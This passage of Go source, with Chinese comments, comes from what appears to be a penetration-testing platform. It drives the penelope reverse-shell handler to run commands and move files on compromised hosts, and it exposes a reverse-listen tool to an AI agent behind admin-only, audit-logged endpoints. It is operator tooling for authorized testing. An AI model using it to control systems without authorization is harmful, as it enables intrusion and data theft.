// 仍在跑，下条命令输出可能带残余，调用方应避免长命令。
func (sh *reverseShell) Exec(ctx context.Context, cmd string, timeout time.Duration) (stdout, stderr string, err error) {
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	ctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	sh.execMu.Lock()
	defer sh.execMu.Unlock()
	out, err := sh.caller.Call(ctx, "exec_in_session", map[string]any{
		"session_id": sh.penID, "command": cmd,
	})
	if err != nil {
		return "", "", fmt.Errorf("session exec: %w", err)
	}
	stdout, err = parseExecOutput(out)
	if err != nil {
		return "", "", fmt.Errorf("session exec: %w", err)
	}
	return stdout, "", nil
}

// ReadFile 经 download_from_session：penelope 把目标侧文件拉到本地
// （~/.penelope/sessions/<name>/downloads/ 下）并返回本地绝对路径，读回字节。
// 非持久 shell（未 auto-upgrade）时 penelope 返回 error，如实上抛。
func (sh *reverseShell) ReadFile(ctx context.Context, path string) ([]byte, error) {
	sh.execMu.Lock()
	defer sh.execMu.Unlock()
	out, err := sh.caller.Call(ctx, "download_from_session", map[string]any{
		"session_id": sh.penID, "remote_path": path,
	})
	if err != nil {
		return nil, fmt.Errorf("session read: %w", err)
	}
	paths, err := parseStringList("downloaded", out)
	if err != nil {
		return nil, fmt.Errorf("session read: %w", err)
	}
	if len(paths) == 0 {
		return nil, errors.New("session read: penelope 未返回下载路径（目标侧无此文件？）")
	}
	if len(paths) > 1 {
		return nil, fmt.Errorf("session read: %q 匹配到 %d 个文件，请给精确路径", path, len(paths))
	}
	// penelope 返回的是它自己落盘的本地路径。这是外部输入，不能直接当可信路径读：
	// 必须落在它约定的下载目录下（否则是路径注入）。校验后再读，失败如实报。
	local, err := sh.safeDownloadPath(paths[0])
	if err != nil {
		return nil, fmt.Errorf("session read: %w", err)
	}
	data, err := os.ReadFile(local)
	if err != nil {
		return nil, fmt.Errorf("session read: 本地下载文件读取失败: %w", err)
	}
	return data, nil
}

// safeDownloadPath 校验 penelope 返回的下载路径，并返回重建后的安全路径。
//
// 规则：必须是绝对路径，且位于某个 <home>/.penelope 之下；返回
// filepath.Join(root, filepath.Base(rel)) —— 固定根 + 纯文件名。
// penelope 的下载产物平铺在 downloads/ 下、不含子目录，这一步不丢信息；
// 任何想用 ../ 跳出根目录的输入都会被 Base 抹掉。用 Base 重建（而不是直接
// 返回原字符串）也让静态分析能证明这里的净化，避免每次都报路径注入。
func (sh *reverseShell) safeDownloadPath(p string) (string, error) {
	if !filepath.IsAbs(p) {
		return "", fmt.Errorf("penelope 返回了非绝对路径（拒绝读取）: %q", p)
	}
	clean := filepath.Clean(p)
	roots := []string{
		filepath.Join(sh.homeDir, ".penelope"),
		filepath.Join(os.Getenv("HOME"), ".penelope"),
	}
	if h, err := os.UserHomeDir(); err == nil {
		roots = append(roots, filepath.Join(h, ".penelope"))
	}
	for _, root := range roots {
		if root == "" || root == ".penelope" {
			continue
		}
		root = filepath.Clean(root)
		rel, err := filepath.Rel(root, clean)
		if err != nil {
			continue
		}
		// filepath.IsLocal 是 Go 1.20 起的标准判定：拒绝绝对路径、拒绝任何
		// 用 .. 跳出当前目录的写法。它同时是静态分析认可的净化点——用官方
		// 语义表达「这条路径只能留在目录内」，比手写字符串前缀判断更可靠。
		if !filepath.IsLocal(rel) {
			continue
		}
		return filepath.Join(root, rel), nil
	}
	return "", fmt.Errorf("penelope 返回的路径不在预期下载目录内（拒绝读取）: %q", p)
}

// WriteFile 经 upload_to_session：先写本地临时文件（basename 必须与目标一致——
// penelope 上传保留本地文件名），remote_path 传目标目录（必须是目录，实测语义）。
func (sh *reverseShell) WriteFile(ctx context.Context, path string, data []byte) error {
	dir, base := splitRemotePath(path)
	if base == "" {
		return fmt.Errorf("session write: 非法目标路径 %q", path)
	}
	// base 来自调用方给的远端路径，直接 Join 到本地临时目录会被 ../ 穿透。
	// 只接受纯文件名（不含分隔符、不是 . / ..）。
	if base == "." || base == ".." || strings.ContainsAny(base, `/\`) || filepath.Base(base) != base {
		return fmt.Errorf("session write: 目标文件名非法 %q", base)
	}
	tmpDir, err := os.MkdirTemp("", "kaiyang-reverse-up-*")
	if err != nil {
		return fmt.Errorf("session write: 本地暂存目录创建失败: %w", err)
	}
	defer os.RemoveAll(tmpDir)
	// 与 ReadFile 同一套净化语义：filepath.IsLocal 拒绝绝对路径与任何 .. 穿透，
	// 且是被静态分析认可的判定点（手写字符判断它不认，会一直报路径注入）。
	if !filepath.IsLocal(base) {
		return fmt.Errorf("session write: 目标文件名非法 %q", base)
	}
	local := filepath.Join(tmpDir, base)
	if err := os.WriteFile(local, data, 0o600); err != nil {
		return fmt.Errorf("session write: 本地暂存失败: %w", err)
	}
	args := map[string]any{"session_id": sh.penID, "local_path": local}
	if dir != "" {
		args["remote_path"] = dir
	}
	sh.execMu.Lock()
	defer sh.execMu.Unlock()
	out, err := sh.caller.Call(ctx, "upload_to_session", args)
	if err != nil {
		return fmt.Errorf("session write: %w", err)
	}
	uploaded, err := parseStringList("uploaded", out)
	if err != nil {
		return fmt.Errorf("session write: %w", err)
	}
	if len(uploaded) == 0 {
		return errors.New("session write: penelope 上传为空（目标目录不可写/非持久 shell？）")
	}
	return nil
}

// Close 尽力 kill_session（会话可能已死，错误吞掉——Registry 清理语义）。
func (sh *reverseShell) Close(ctx context.Context) error {
	_, _ = sh.caller.Call(ctx, "kill_session", map[string]any{"session_id": sh.penID})
	return nil
}

// --- init / 工具装配 ---

// initReverse 建反弹 handler（单例，懒起进程）。平台重启 = 上期 penelope 的 MCP
// token/端口随进程丢失，存活 reverse 会话不可恢复：诚实标 dead（不装活），重生
// 交给下次 reverse_listen。失败只记日志，不拖垮启动。
func (s *Server) initReverse(dataDir string) {
	if s.m == nil || s.m.pg == nil || s.sessions == nil {
		return
	}
	recs, err := s.sessions.store.ListAlive(s.ctx)
	if err != nil {
		log.Printf("[reverse] 启动清理读取失败: %v", err)
	} else {
		marked := 0
		for _, rec := range recs {
			if !strings.EqualFold(strings.TrimSpace(rec.Kind), reverseSessionKind) {
				continue
			}
			if err := s.sessions.store.UpdateStatus(s.ctx, rec.ID, reverseSessionDead,
				"MCP 接入参数随进程丢失，reverse 会话不可恢复"); err == nil {
				marked++
			}
		}
		if marked > 0 {
			log.Printf("[reverse] 启动清理：%d 条上期 reverse 会话标 dead（进程内存态，不可恢复）", marked)
		}
	}
	s.reverse = newPenelopeHandler(s.ctx, dataDir, s.sessions.store, s.sessions.reg, s.m.Assets())
	agent.SetReverseRunner(func(ctx context.Context, req agent.ReverseListenRequest) (agent.ReverseListenResult, error) {
		return s.runReverseListen(ctx, req)
	})
	go func() { <-s.ctx.Done(); s.reverse.close() }()
}

// runReverseListen 是工具/HTTP 共用的「确保监听并立即对账」实现。
func (s *Server) runReverseListen(ctx context.Context, req agent.ReverseListenRequest) (agent.ReverseListenResult, error) {
	var out agent.ReverseListenResult
	if s.reverse == nil {
		return out, errors.New("反弹 shell handler 未启用（数据库/会话子系统未就绪）")
	}
	if req.TaskID <= 0 {
		return out, errors.New("需要任务上下文（task_id 必填）：同步进来的会话必须归属某个任务")
	}
	port := req.Port
	if port <= 0 {
		port = defaultReversePort
	}
	if port > 65535 {
		return out, fmt.Errorf("port 非法：%d", port)
	}
	iface := strings.TrimSpace(req.Iface)
	if iface == "" {
		iface = "127.0.0.1"
	}
	if net.ParseIP(iface) == nil {
		return out, fmt.Errorf("iface 非法（需 IP）: %s", iface)
	}
	ri := agent.RunInfoFrom(ctx)
	if err := s.reverse.ensure(ctx, port, iface, req.TaskID, ri.IntentID); err != nil {
		return out, err
	}
	cb := s.ResolveConnectBack(port)
	host := strings.TrimSpace(cb.LHOST)
	if host == "" {
		host = "127.0.0.1"
	}
	active, syncErr := s.reverse.SyncSessions(ctx)
	out = agent.ReverseListenResult{
		ListenAddr:    net.JoinHostPort(iface, fmt.Sprint(port)),
		CallbackHost:  host,
		CallbackAddr:  net.JoinHostPort(host, fmt.Sprint(port)),
		Payloads:      reversePayloads(host, port),
		PenelopeLog:   s.reverse.logPath(port),
		ActiveReverse: active,
		Note: "让目标回连 callback_addr 后，新会话 10s 内自动进 sessions 台账（kind=reverse）并可用 " +
			"session_exec 操作；iface=127.0.0.1 时只有本机/隧道内回连能到达。",
	}
	if syncErr != nil {
		out.SyncWarning = syncErr.Error()
	}
	return out, nil
}

// status 返回 handler 运行态（给 /api/reverse/status）。
func (h *PenelopeHandler) status() map[string]any {
	h.mu.Lock()
	defer h.mu.Unlock()
	m := map[string]any{
		"enabled":          true,
		"running":          h.running,
		"penelope_path":    h.binPath,
		"python":           h.python,
		"sessions":         len(h.pen),
		"sync_interval_ms": reverseSyncInterval.Milliseconds(),
	}
	if _, err := os.Stat(h.binPath); err == nil {
		m["penelope_present"] = true
	} else {
		m["penelope_present"] = false
	}
	m["mcp_transport"] = h.transport
	if h.running {
		m["listen_addr"] = net.JoinHostPort(h.listenIface, fmt.Sprint(h.listenPort))
		// socket 通道没有 TCP 端口，报 unix 路径才有诊断价值。
		if h.transport == "socket" {
			m["mcp_addr"] = "unix:" + h.sockPath
		} else {
			m["mcp_addr"] = fmt.Sprintf("127.0.0.1:%d", h.mcpPort)
		}
		m["penelope_log"] = h.logPath(h.listenPort)
	}
	return m
}

// ---------------- HTTP API（/api/reverse，RBAC = c2 模块，默认 admin-only） ----------------

// GET /api/reverse/status
func (s *Server) reverseStatus(w http.ResponseWriter, r *http.Request) {
	if s.reverse == nil {
		writeJSON(w, http.StatusOK, map[string]any{
			"enabled": false,
			"reason":  "会话子系统未启用（数据库不可用）",
		})
		return
	}
	writeJSON(w, http.StatusOK, s.reverse.status())
}

// POST /api/reverse/listen {port, iface, task_id}
func (s *Server) reverseListen(w http.ResponseWriter, r *http.Request) {
	if s.reverse == nil {
		writeErr(w, http.StatusServiceUnavailable, "反弹 shell handler 未启用（数据库/会话子系统未就绪）")
		return
	}
	var req struct {
		Port   int    `json:"port"`
		Iface  string `json:"iface"`
		TaskID int64  `json:"task_id"`
	}
	if !decodeJSON(w, r, &req, maxSmallJSONBodyBytes) {
		return
	}
	res, err := s.runReverseListen(r.Context(), agent.ReverseListenRequest{
		TaskID: req.TaskID, Port: req.Port, Iface: req.Iface,
	})
	if err != nil {
		writeErr(w, http.StatusBadGateway, err.Error())
		return
	}
	if pg := s.pg(w); pg != nil {
		pg.RecordAudit(auditActor(r), "c2", "reverse_listen", "success", clientIP(r),
			fmt.Sprintf("确保反弹监听 %s（任务 #%d）", res.ListenAddr, req.TaskID),
			map[string]any{"task_id": req.TaskID, "listen_addr": res.ListenAddr})
	}
	writeJSON(w, http.StatusOK, res)
}

// POST /api/reverse/stop
func (s *Server) reverseStop(w http.ResponseWriter, r *http.Request) {
	if s.reverse == nil {
		writeErr(w, http.StatusServiceUnavailable, "反弹 shell handler 未启用")
		return
	}
	s.reverse.close()
	if pg := s.pg(w); pg != nil {
		pg.RecordAudit(auditActor(r), "c2", "reverse_stop", "success", clientIP(r),
			"回收 penelope handler", nil)
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true})
}
